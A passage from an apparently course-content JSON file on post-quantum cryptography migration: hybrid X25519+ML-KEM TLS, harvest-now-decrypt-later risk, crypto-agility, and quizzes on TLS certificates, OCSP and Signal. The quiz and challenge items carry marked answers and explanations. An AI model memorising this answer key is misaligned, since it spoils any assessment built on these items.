            "step3sol": "One: algorithm inventory; every use of RSA, ECDSA, ECDH, AES and hashes, with owner and data lifetime; deliverable is the searchable register. Two: hybrid key exchange deployment for TLS termination (the artifact's X25519MLKEM768 pattern); deliverable is a staged rollout with handshake-failure monitoring. Three: signature and certificate migration path for code signing and PKI; deliverable is a signed-pilot artifact. Four: re-encryption paths for long-lived data; deliverable is a tested migration for one data class. Order matters: you cannot migrate what you have not inventoried.",
            "blank": "Blank slate: write the one-page quantum-readiness brief for your engineering org: which algorithms in the l1 crypto baseline are at risk and why (Shor versus Grover, one sentence each), which recorded data classes need protection first, and the hybrid mechanism from this module's artifact explained in three sentences a manager can repeat."
          },
          "critique": {
            "brief": "An infrastructure lead's migration plan reads well. One line quietly leaves the most-harvested surface unprotected.",
            "code": "PQC MIGRATION PLAN v1\n1. Inventory algorithms (Q1).\n2. Migrate internal TLS to hybrid key exchange.\n3. Migrate code signing to ML-DSA.\n4. Data at rest: AES-256 is quantum-safe,\n   no action. External-facing TLS: phase 2\n   next year; customers negotiate anyway.",
            "fix": "Deferring external-facing TLS is exactly backwards: external sessions are the ones third parties can record passively today; the harvest surface is the publicly visible traffic, while internal traffic is the harder capture. And 'customers negotiate anyway' is the harvest's best friend: negotiation advertises what is still classical. Correct: hybrid key exchange lands on external endpoints first, internal second. The broken assumption: that exposure follows organizational boundaries instead of observability; the internet can photograph your safes; your LAN mostly cannot."
          },
          "intro": "<p>Large-scale quantum computers do not exist yet, but <strong>Harvest Now, Decrypt Later (HNDL)</strong> attacks are happening today: adversaries record encrypted traffic now to crack it years from now. Preparing means adopting <strong>NIST Post-Quantum Cryptography (PQC)</strong> standards and building <strong>crypto-agility</strong> so you can swap algorithms cleanly.</p>",
          "artifact": {
            "caption": "TLS 1.3 hybrid key share (X25519MLKEM768)",
            "type": "log",
            "body": "ClientHello\n  key_share: x25519mlkem768\n    - <span class=\"kw\">X25519 ephemeral share (32 bytes)</span>\n    - <span class=\"kw\">ML-KEM-768 encapsulation key (1184 bytes)</span>\n  supported_groups: x25519mlkem768, x25519, secp256r1\nServerHello\n  key_share: x25519mlkem768 (ML-KEM ciphertext, 1088 bytes)\n<span class=\"err\"># shared secret = concat(ML-KEM shared secret, X25519 shared secret)</span>\n<span class=\"cm\"># if one leg falls, the other still protects the session key</span>",
            "notes": "<p><span class=\"an\">Read</span>Hybrid means the session key derives from both a lattice KEM and classical ECDH: quantum-vulnerable later, or a broken PQ implementation later; either way one surviving leg protects the key. This is the deployed migration shape in TLS 1.3 today.</p>"
          },
          "explain": "<div class=\"explain\"><h4>What quantum breaks vs. what survives</h4><ul><li><strong>Broken by Shor's algorithm</strong>: <strong>RSA</strong>, <strong>Diffie-Hellman</strong>, and <strong>Elliptic Curve (ECC / ECDSA)</strong> all break once a large fault-tolerant quantum computer arrives.</li><li><strong>Still strong (Grover's algorithm only halves effective bits)</strong>: <strong>AES-256</strong> (remains at 128-bit quantum security) and <strong>SHA-384 / SHA-512</strong> hold up fine.</li></ul><h4>NIST PQC standards &amp; hybrid mode</h4><p>NIST standardized lattice-based replacements: <strong>ML-KEM</strong> (formerly Kyber) for key exchange, and <strong>ML-DSA</strong> (formerly Dilithium) / <strong>SLH-DSA</strong> for signatures. Today, browsers and TLS servers deploy <strong>hybrid key exchange</strong> (combining classic X25519 + ML-KEM) so you are protected even if one algorithm has a flaw.</p><h4>Crypto-agility</h4><p>Hardcoding algorithms and key sizes into apps makes migration painful. Inventory where crypto lives today and design configs so algorithms can be swapped without rewriting code.</p></div>",
          "simple": {
            "title": "Two legs one key",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">X25519 leg</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">ML-KEM leg</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">hybrid key</text></svg>"
          },
          "recall": "Shor's breaks RSA/ECC; AES-256 and SHA-384 survive. Defend against Harvest-Now-Decrypt-Later today with hybrid TLS (X25519 + ML-KEM) and crypto-agility.",
          "quiz": [
            {
              "q": "In the artifact, why concatenate the ML-KEM and X25519 secrets instead of using ML-KEM alone?",
              "o": [
                "ML-KEM output is too short to use directly",
                "Hybrid key exchange keeps classical security if the PQ algorithm or implementation later fails; either surviving leg still protects the key",
                "X25519 is mandatory in every TLS 1.3 deployment",
                "Concatenation doubles the handshake throughput"
              ],
              "a": 1,
              "why": "New algorithms carry implementation risk; combining with proven classical DH means neither a PQ break nor a PQ bug alone exposes the session.",
              "d": {
                "0": "ML-KEM-768's output is a full-strength shared secret; the claim invents a size problem; the real reason for the hybrid is failure-class coverage, which the correct option states.",
                "2": "X25519 is the most common group, not a mandatory one; the concatenation design would survive with any classical leg; the requirement is independence, not that specific curve.",
                "3": "Two key agreements cost more than one; the design trades handshake bytes and time for resilience; throughput doubling is not a property of concatenation."
              }
            },
            {
              "q": "Your inventory: RSA-2048 TLS termination, ECDSA code signing, AES-256-GCM data at rest. Which items are exposed by harvest-now-decrypt-later?",
              "o": [
                "AES-256-GCM; quantum search halves its strength",
                "RSA-2048 and ECDSA; Shor's algorithm breaks factoring and discrete log, so recorded sessions and old signatures are at risk; AES-256 remains acceptable",
                "All three equally, since quantum breaks all public-key and symmetric crypto",
                "None; post-quantum migration is a vendor marketing concern"
              ],
              "a": 1,
              "why": "Grover's algorithm only mildly pressures AES-256 (use bigger keys, done); Shor's algorithm fully breaks the RSA/ECDSA primitives.",
              "d": {
                "0": "Grover's algorithm gives a quadratic speedup; halving effective strength, which AES-256's margin absorbs; 'halves its strength' overstates, and the RSA/ECDSA items are the ones Shor breaks outright.",
                "2": "Quantum does not break all crypto equally; Shor breaks factoring and discrete log; symmetric primitives only face Grover's quadratic search, a categorically smaller effect.",
                "3": "Post-quantum migration is a recorded-today problem; harvest-now-decrypt-later makes the deadline today's capture date, not the vendor's roadmap."
              }
            },
            {
              "q": "What does crypto-agility require in practice beyond buying new libraries?",
              "o": [
                "Longer certificate validity periods",
                "A centralized algorithm inventory, parameterized configuration, tested re-encryption/re-signing paths, and documented migration plans per data class",
                "Migrating everything to symmetric-only cryptography",
                "Waiting until NIST finalizes every remaining standard"
              ],
              "a": 1,
              "why": "Agility is an operational property: you must know where each algorithm is used and be able to replace it; inventory and rehearsed migration, not procurement.",
              "d": {
                "0": "Longer validity periods increase re-signing exposure, not agility; agility is the ability to swap algorithms quickly, which long-lived artifacts obstruct.",
                "2": "Symmetric-only migration is impossible for key exchange and signatures over untrusted networks; public-key crypto exists precisely because symmetric distribution needs it; the l1 lesson grounds this.",
                "3": "Standards exist now (ML-KEM, ML-DSA); waiting for the last standard delays inventory and hybrid work that no future standard will do for you."
              }
            },
            {
              "q": "Your l2 wireless lesson covered WPA2-Enterprise with EAP-TLS, where the supplicant and server authenticate with RSA/ECDSA certificates. A colleague asks whether recorded wireless authentication handshakes are harvest-now-decrypt-later targets. What is the correct analysis?",
              "o": [
                "No; wireless frames are protected by AES-CCMP, so recording is useless",
                "Yes, partially: recorded EAP-TLS exchanges that rely on RSA or ECC certificate key exchanges are decryptable by a future quantum adversary; same Shor's-algorithm exposure as TLS; the AES-protected data frames are a separate, largely safe layer, exactly mirroring the l1 distinction this module reuses",
                "Only WPA2-Personal is affected; enterprise mode is quantum-safe by definition",
                "Wireless handshakes cannot be recorded once WPA3 ships"
              ],
              "a": 1,
              "why": "The exposure follows the public-key algorithm, not the medium: certificate-based handshakes using RSA/ECC are harvestable regardless of whether they run over Ethernet or wireless; symmetric data frames remain in the AES camp.",
              "d": {
                "0": "AES-CCMP protects the data frames, not the certificate handshake inside EAP-TLS; the recording target is the public-key exchange, which AES never covered.",
                "2": "Enterprise versus personal changes the authentication model, not the math; both can rest on RSA/ECC, which Shor's algorithm breaks regardless of the mode.",
                "3": "WPA3 changes the personal-network mechanism (SAE) and adds PMF; it does not erase recorded traffic from WPA2-era captures or remove RSA/ECC from enterprise certificate chains."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "A TLS 1.3 trace shows the full message sequence. Which message binds the server's certificate to this handshake?",
          "o": [
            "The ServerHello key_share",
            "CertificateVerify; a signature over the transcript made with the certificate's private key",
            "EncryptedExtensions, sent under the session keys",
            "The NewSessionTicket issued after completion"
          ],
          "a": 1,
          "why": "Signing the transcript proves possession of the certificate key for exactly this exchange; earlier messages carry no signature.",
          "d": {
            "0": "The ServerHello key share is ephemeral and unauthenticated at that point; anyone could have sent it; the binding arrives when the certificate's key signs the transcript.",
            "2": "EncryptedExtensions prove possession of the key-agreement result, which an active attacker running their own key agreement also holds; only a signature made with the certificate's private key binds the identity.",
            "3": "The NewSessionTicket is issued after authentication completes; it is resumption material for future sessions, not proof about the current one."
          }
        },
        {
          "q": "openssl reports verify code 10 (expired) while OCSP says good. Explain both results.",
          "o": [
            "The OCSP responder cached a stale answer",
            "Two independent checks: client-side validity dates failed (expired), while revocation status is genuinely 'not revoked'; expiry and revocation are separate properties",
            "The certificate chain is incomplete",
            "TLS 1.3 does not check certificate expiry"
          ],
          "a": 1,
          "why": "An unrevoked certificate can still be expired; the responder answers revocation only, and the client independently evaluates the validity window.",
          "d": {
            "0": "A stale cache would show a previous status, possibly revoked; the responder's answer is fully consistent with current state once you separate revocation from validity.",
            "2": "An incomplete chain produces a different verify code (20/21, path building); code 10 is specifically the validity-date check failing.",
            "3": "TLS 1.3 clients absolutely check certificate expiry; the version change altered the handshake's shape, not the validity evaluation every client performs."
          }
        },
        {
          "q": "A private key for a public TLS certificate is suspected compromised. Minimal correct action?",
          "o": [
            "Reissue on the same key with a longer validity period",
            "Revoke the certificate, generate a fresh key pair, reissue, and ensure relying parties check revocation status",
            "Wait for the certificate's natural expiry",
            "Move the service behind a CDN and change nothing"
          ],
          "a": 1,
          "why": "Trust in the old pair must be revoked, and the compromise itself demands new key material; anything less leaves either trust or the key broken.",
          "d": {
            "0": "Reissuing on the same key republishes the compromised material; the compromise lives in the private key, which nothing in this plan replaces.",
            "2": "Waiting for natural expiry leaves the stolen key trusted for the remaining validity; every day is exposure; and 'waiting' is not an incident response.",
            "3": "A CDN changes traffic routing, not trust; the stolen key still signs valid handshakes anywhere the certificate is accepted."
          }
        },
        {
          "q": "Signal protocol: why delete each message key immediately after use?",
          "o": [
            "To save storage on constrained devices",
            "Per-message forward secrecy; compromise of the current ratchet state cannot decrypt past messages",
            "Required by the server's message retention policy",
            "It prevents messages from being reordered"
          ],
          "a": 1,
          "why": "One-way key derivation plus deletion means yesterday's ciphertext is unreadable from today's compromised key; the ratchet only moves forward.",
          "d": {
            "0": "Storage savings are a rounding error; message keys are 32 bytes; the deletion exists for the forward-secrecy property, not housekeeping.",
            "2": "Retention policy is the server's concern; key deletion happens on the endpoints after decryption, where the server's policy does not reach.",
            "3": "Message ordering is handled by sequence numbers in the ratchet header; key deletion has no effect on ordering, which is enforced independently."
          }
        },
        {
          "q": "Harvest-now-decrypt-later: which data is most at risk from a future quantum adversary?",
          "o": [
            "Today's AES-256-encrypted archives",
            "Today's RSA/ECDH-protected TLS sessions; captured ciphertext can be decrypted once factoring/discrete-log quantum attacks mature; symmetric data remains comparatively safe",
            "Password hashes with per-user salts",
            "Software updates already installed and verified"
          ],
          "a": 1,
          "why": "Recorded public-key-protected traffic is the target: adversaries store it now and decrypt when Shor-scale machines exist; AES-256 and salted hashes hold.",
          "d": {
            "0": "AES-256 archives face only Grover's quadratic speedup; with key headroom they hold; the harvest targets public-key-protected material, which option 2 names.",
            "2": "Salted password hashes face offline guessing whose difficulty is set by the hash function and the salt; a quantum speedup applies to search but the class of attack and its feasibility differ from recorded-ciphertext decryption; they are not the primary harvest target.",
            "3": "Already-installed verified updates are past events; the harvest targets confidentiality of recorded data, not integrity of completed installs; signature verification happened at install time."
          }
        }
      ]
    }
  ]
});
